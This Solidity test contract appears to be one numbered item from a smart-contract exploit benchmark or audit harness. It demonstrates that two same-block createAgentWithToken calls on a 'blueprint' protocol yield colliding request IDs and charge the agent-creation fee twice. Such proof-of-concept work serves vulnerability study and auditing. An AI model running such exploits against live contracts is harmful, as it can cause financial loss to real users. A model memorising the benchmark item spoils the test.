// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _attacker(attacker);
        _protocol(address(blueprint));
        _victim(feeWallet);
        _measureToken(address(mockToken));

        // Admin setup: enable mockToken and set create-agent fee.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100 ether);

        // Fund attacker and approve the protocol.
        mockToken.mint(attacker, 1000 ether);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Two calls in the same block for the same projectId, different serverURL.
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "server1", address(mockToken)
        );
        bytes32 req2 = blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "server2", address(mockToken)
        );
        vm.stopPrank();

        // Harmful outcome: colliding request IDs and double fee payment.
        assertEq(req1, req2, "request IDs should collide");
        assertEq(mockToken.balanceOf(feeWallet), 200 ether, "fee should be paid twice");
    }
}
